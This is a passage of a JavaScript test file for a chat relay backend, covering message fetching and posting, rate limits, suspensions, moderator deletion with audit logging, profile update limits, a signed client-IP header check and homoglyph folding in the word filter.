    assert.equal(data.messages[1].body, "second");
    assert.deepEqual(data.online, [
      { id: 1, username: "hexwitch", role: "mod" },
      { id: 2, username: "crt_kid", role: "user" },
    ]);
    assert.equal(data.last_id, 2);
    assert.equal(data.missed, false);
    // a read never writes
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("get_chat reads only the ids after since_id", async () => {
  const stub = tursoStub((sql, args) => {
    if (sql.includes("FROM chat_messages WHERE id > ?")) {
      // the only tenable answer: the query is bounded by the caller's stamp
      assert.equal(args[0], "2");
      assert.match(sql, /ORDER BY id ASC/);
      return { cols: CHAT_COLUMNS, rows: [chatRowCells({ id: 3, body: "new" })] };
    }
    if (sql.includes("is_owner, is_mod FROM users")) {
      return { cols: ["id", "username", "is_owner", "is_mod"], rows: [] };
    }
    if (sql.includes("MIN(id)")) {
      return { cols: ["oldest", "newest"], rows: [[intCell(1), intCell(3)]] };
    }
    return null;
  });
  try {
    const response = await getChat(LINK_ENV, { since_id: 2 });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.deepEqual(
      data.messages.map((message) => message.id),
      [3],
    );
    assert.equal(data.missed, false);
  } finally {
    stub.restore();
  }
});

test("get_chat tells a client whose stamp fell out of the window", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM chat_messages WHERE id > ?")) {
      return { cols: CHAT_COLUMNS, rows: [chatRowCells({ id: 60 })] };
    }
    if (sql.includes("is_owner, is_mod FROM users")) {
      return { cols: ["id", "username", "is_owner", "is_mod"], rows: [] };
    }
    if (sql.includes("MIN(id)")) {
      return { cols: ["oldest", "newest"], rows: [[intCell(51), intCell(150)]] };
    }
    return null;
  });
  try {
    const data = await (await getChat(LINK_ENV, { since_id: 20 })).json();
    assert.equal(data.missed, true);
    assert.equal(data.oldest_id, 51);
    assert.equal(data.last_id, 150);
  } finally {
    stub.restore();
  }
});

test("send_chat stores one line and prunes past the window", async () => {
  const stub = chatStub();
  try {
    const response = await sendChat(LINK_ENV, {
      token: sessionToken(1),
      body: "hello   room",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.message.body, "hello room");
    assert.equal(data.message.id, 77);
    assert.equal(data.message.is_action, 0);
    const insert = stub.writes.find((entry) =>
      entry.sql.startsWith("INSERT INTO chat_messages"),
    );
    assert.ok(insert);
    assert.deepEqual(insert.args.slice(0, 5), [
      "1",
      "hexwitch",
      "user",
      "hello room",
      "0",
    ]);
    const prune = stub.writes.find((entry) =>
      entry.sql.startsWith("DELETE FROM chat_messages"),
    );
    assert.ok(prune);
    assert.match(prune.sql, /MAX\(id\) - \?/);
    assert.deepEqual(prune.args, ["100"]);
    // the chat id is tracked, but the shared feed version is not bumped
    assert.ok(
      stub.writes.some((entry) =>
        entry.sql.includes("SET last_chat_id"),
      ),
    );
    assert.ok(
      !stub.writes.some((entry) =>
        entry.sql.startsWith("INSERT INTO state_meta (id, version"),
      ),
    );
  } finally {
    stub.restore();
  }
});

test("send_chat turns /me into an emote", async () => {
  const stub = chatStub();
  try {
    const response = await sendChat(LINK_ENV, {
      token: sessionToken(1),
      body: "/me waves at the room",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.message.is_action, 1);
    assert.equal(data.message.body, "waves at the room");
    const insert = stub.writes.find((entry) =>
      entry.sql.startsWith("INSERT INTO chat_messages"),
    );
    assert.deepEqual(insert.args.slice(3, 5), ["waves at the room", "1"]);

    const empty = await sendChat(LINK_ENV, {
      token: sessionToken(1),
      body: "/me",
    });
    assert.equal(empty.status, 400);
  } finally {
    stub.restore();
  }
});

test("send_chat refuses a filtered line and an unknown command", async () => {
  const stub = chatStub();
  try {
    const blocked = await sendChat(
      { ...LINK_ENV, ENAID_BLOCKED_TERMS: "meanie" },
      { token: sessionToken(1), body: "hey meanie" },
    );
    assert.equal(blocked.status, 400);
    assert.equal((await blocked.json()).code, "blocked");

    const command = await sendChat(LINK_ENV, {
      token: sessionToken(1),
      body: "/nuke",
    });
    assert.equal(command.status, 400);

    const empty = await sendChat(LINK_ENV, {
      token: sessionToken(1),
      body: "   ",
    });
    assert.equal(empty.status, 400);

    const long = await sendChat(LINK_ENV, {
      token: sessionToken(1),
      body: "x".repeat(281),
    });
    assert.equal(long.status, 400);

    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("send_chat is cooled down to one line every 1.5s", async () => {
  const stub = chatStub();
  try {
    const first = await sendChat(LINK_ENV, {
      token: sessionToken(1),
      body: "first",
    });
    assert.equal(first.status, 200);
    const second = await sendChat(LINK_ENV, {
      token: sessionToken(1),
      body: "second",
    });
    assert.equal(second.status, 429);
    const data = await second.json();
    assert.equal(data.code, "rate_limited");
    assert.ok(Number(second.headers.get("retry-after")) >= 1);
  } finally {
    stub.restore();
  }
});

test("send_chat is capped at twenty lines a minute", async () => {
  const realNow = Date.now;
  let clock = realNow.call(Date);
  // time is frozen inside one request and moved 1.6s between them: enough to
  // clear the 1.5s cooldown, so only the minute cap can refuse a line
  Date.now = () => clock;
  const stub = chatStub();
  try {
    const token = sessionToken(1);
    for (let index = 0; index < 20; index += 1) {
      clock += 1600;
      const response = await sendChat(LINK_ENV, { token, body: `line ${index}` });
      assert.equal(response.status, 200);
    }
    clock += 1600;
    const capped = await sendChat(LINK_ENV, { token, body: "one too many" });
    assert.equal(capped.status, 429);
  } finally {
    stub.restore();
    Date.now = realNow;
  }
});

test("send_chat refuses a suspended account", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return {
        cols: [...USER_COLUMNS, "suspended_until", "suspend_reason"],
        rows: [
          [
            ...userRowCells(),
            intCell(Math.floor(Date.now() / 1000) + 600),
            textCell("spam"),
          ],
        ],
      };
    }
    return null;
  });
  try {
    const response = await sendChat(LINK_ENV, {
      token: sessionToken(1),
      body: "let me in",
    });
    assert.equal(response.status, 403);
    assert.equal((await response.json()).code, "suspended");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("send_chat refuses a banned handle and a missing session", async () => {
  const stub = tursoStub(() => ({ cols: USER_COLUMNS, rows: [] }));
  try {
    const banned = await sendChat(LINK_ENV, {
      token: sessionToken(9),
      body: "hello",
    });
    assert.equal(banned.status, 401);

    const anonymous = await sendChat(LINK_ENV, { body: "hello" });
    assert.equal(anonymous.status, 401);
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("delete_chat_message is for [mod] and [owner] only", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return { cols: USER_COLUMNS, rows: [userRowCells({ id: 2, is_mod: 0 })] };
    }
    return null;
  });
  try {
    const response = await deleteChatMessage(LINK_ENV, {
      token: sessionToken(2),
      message_id: 5,
    });
    assert.equal(response.status, 403);
    assert.equal((await response.json()).code, "forbidden");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("delete_chat_message removes the line and writes the audit row", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return { cols: USER_COLUMNS, rows: [userRowCells({ id: 1, is_mod: 1 })] };
    }
    if (sql.startsWith("SELECT id, username, body FROM chat_messages")) {
      return {
        cols: ["id", "username", "body"],
        rows: [[intCell(5), textCell("crt_kid"), textCell("spam")]],
      };
    }
    if (
      sql.startsWith("DELETE FROM chat_messages") ||
      sql.includes("INSERT INTO mod_audit")
    ) {
      return { write: true, affected: 1 };
    }
    return null;
  });
  try {
    const response = await deleteChatMessage(
      LINK_ENV,
      { token: sessionToken(1), message_id: 5, reason: "spam" },
    );
    assert.equal(response.status, 200);
    assert.equal((await response.json()).deleted, 5);
    const removed = stub.writes.find((entry) =>
      entry.sql.startsWith("DELETE FROM chat_messages"),
    );
    assert.deepEqual(removed.args, ["5"]);
    const audit = stub.writes.find((entry) =>
      entry.sql.includes("INSERT INTO mod_audit"),
    );
    assert.ok(audit);
    assert.equal(audit.args[0], "1");
    assert.equal(audit.args[1], "hexwitch");
    assert.equal(audit.args[2], "#5 @crt_kid");
    assert.equal(audit.args[3], "spam");
  } finally {
    stub.restore();
  }
});

test("delete_chat_message reports a line that is already gone", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return { cols: USER_COLUMNS, rows: [userRowCells({ id: 1, is_owner: 1 })] };
    }
    if (sql.startsWith("SELECT id, username, body FROM chat_messages")) {
      return { cols: ["id", "username", "body"], rows: [] };
    }
    return null;
  });
  try {
    const response = await deleteChatMessage(LINK_ENV, {
      token: sessionToken(1),
      message_id: 99,
    });
    assert.equal(response.status, 404);
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

// ------------------------------------------------------- audit fixes

test("an unsigned mirror address header never chooses the bucket", async () => {
  const request = (headers) =>
    new Request("https://relay.test/", { method: "POST", headers });
  // the caller controls this header, so without a shared secret it is ignored
  assert.equal(
    await clientIp(
      request({
        "x-mirror-client-ip": "203.0.113.9",
        "cf-connecting-ip": "198.51.100.4",
      }),
      {},
    ),
    "198.51.100.4",
  );
  // a signature with no secret configured proves nothing either
  assert.equal(
    await clientIp(
      request({
        "x-mirror-client-ip": "203.0.113.9",
        "x-mirror-timestamp": String(Math.floor(Date.now() / 1000)),
        "x-mirror-sig": "a".repeat(64),
        "cf-connecting-ip": "198.51.100.4",
      }),
      {},
    ),
    "198.51.100.4",
  );

  // a mirror that signs the address it saw still gets per-client buckets
  const secret = "mirror-secret";
  const stamp = String(Math.floor(Date.now() / 1000));
  const sig = createHmac("sha256", secret)
    .update(`${stamp}:203.0.113.9`)
    .digest("hex");
  const signed = (when, signature) =>
    request({
      "x-mirror-client-ip": "203.0.113.9",
      "x-mirror-timestamp": when,
      "x-mirror-sig": signature,
      "cf-connecting-ip": "198.51.100.4",
    });
  assert.equal(
    await clientIp(signed(stamp, sig), { MIRROR_HMAC_SECRET: secret }),
    "203.0.113.9",
  );

  // an old signature is not replayed into its own bucket
  const oldStamp = String(Math.floor(Date.now() / 1000) - 3600);
  const oldSig = createHmac("sha256", secret)
    .update(`${oldStamp}:203.0.113.9`)
    .digest("hex");
  assert.equal(
    await clientIp(signed(oldStamp, oldSig), { MIRROR_HMAC_SECRET: secret }),
    "198.51.100.4",
  );
});

test("a suspended [mod] loses the moderation powers too", async () => {
  const stub = stubSuspended({
    is_owner: 1,
    is_mod: 1,
    suspended_until: unixNow() + 3600,
    suspend_reason: "spam",
  });
  try {
    const token = sessionToken(3);
    const calls = [
      pinPost(LINK_ENV, { token, post_id: 1 }),
      deletePost(LINK_ENV, { token, post_id: 1 }),
      banUser(LINK_ENV, { token, user_id: 2, reason: "harassment" }),
      unbanUsername(LINK_ENV, { token, username: "crt_kid" }),
      grantBadge(LINK_ENV, { token, user_id: 2, badge: "helper" }),
      setMod(LINK_ENV, { token, user_id: 2, is_mod: 1 }),
      deleteChatMessage(LINK_ENV, { token, message_id: 5 }),
    ];
    for (const response of await Promise.all(calls)) {
      assert.equal(response.status, 403);
      assert.equal((await response.json()).code, "suspended");
    }
    assert.equal(stub.writes.length, 0, "a muted [mod] writes nothing");
  } finally {
    stub.restore();
  }
});

test("update_profile is capped at six saves per ten minutes", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 77, username: "capcheck" })],
      };
    }
    if (sql.startsWith("UPDATE users SET")) return { write: true };
    return null;
  });
  try {
    const statuses = [];
    for (let index = 0; index < 7; index += 1) {
      const response = await updateProfile(LINK_ENV, {
        token: sessionToken(77),
        bio: `bio ${index}`,
      });
      statuses.push(response.status);
    }
    assert.deepEqual(statuses.slice(0, 6), [200, 200, 200, 200, 200, 200]);
    assert.equal(statuses[6], 429);
  } finally {
    stub.restore();
  }
});

test("a save that changes nothing leaves the feed generation alone", async () => {
  const cols = [...USER_COLUMNS, "bio", "ascii_avatar", "accent_color", "status"];
  const cells = () => [
    ...userRowCells({ id: 78, username: "steady" }),
    textCell("old bio"),
    textCell("art portrait"),
    textCell("#7bd88f"),
    textCell("away"),
  ];
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return { cols, rows: [cells()] };
    }
    return null;
  });
  try {
    const response = await updateProfile(LINK_ENV, {
      token: sessionToken(78),
      bio: "old bio",
      ascii_avatar: "art portrait",
      accent_color: "#7bd88f",
      status: "away",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.user.bio, "old bio");
    assert.equal(stub.writes.length, 0, "no write, so no state bump");
  } finally {
    stub.restore();
  }
});

test("a custom status is saved as free text and capped at 80 chars", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 79, username: "statuscheck" })],
      };
    }
    if (sql.startsWith("UPDATE users SET")) return { write: true };
    return null;
  });
  try {
    const long = await updateProfile(LINK_ENV, {
      token: sessionToken(79),
      status: "x".repeat(81),
    });
    assert.equal(long.status, 400);
    assert.match((await long.json()).error, /status must be under 80 chars/);
    assert.equal(stub.writes.length, 0);
    const saved = await updateProfile(LINK_ENV, {
      token: sessionToken(79),
      status: "  shipping\nfixes  ",
    });
    assert.equal(saved.status, 200);
    assert.equal(stub.writes.at(-1).args[3], "shipping fixes");
  } finally {
    stub.restore();
  }
});

test("send_dm refuses a numeric recipient id that names no row", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") return meRow();
    return null;
  });
  try {
    const response = await sendDm(LINK_ENV, {
      token: sessionToken(1),
      recipient_id: 424242,
      body: "hello",
    });
    assert.equal(response.status, 404);
    assert.equal((await response.json()).error, "no such operator");
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("cyrillic and greek lookalikes fold to the latin term", async () => {
  const stub = stubWordLists({ blanket: ["badword"], standalone: ["rape"] });
  try {
    // "bаdword" and "rаpe" carry a cyrillic а, which used to slip past
    assert.equal(normalizeForFilter("b\u0430dword"), "badword");
    assert.ok(await hasBlockedContent({}, "you b\u0430dw0rd"));
    assert.ok(await hasBlockedContent({}, "r\u0430pe"));
    // a greek alpha reads as an a too
    assert.ok(await hasBlockedContent({}, "b\u03b1dword"));
    // an ordinary non-latin sentence stays clean
    assert.ok(!(await hasBlockedContent({}, "\u0445\u043e\u0440\u043e\u0448\u0438\u0439 \u0434\u0435\u043d\u044c")));
  } finally {
    stub.restore();
  }
});
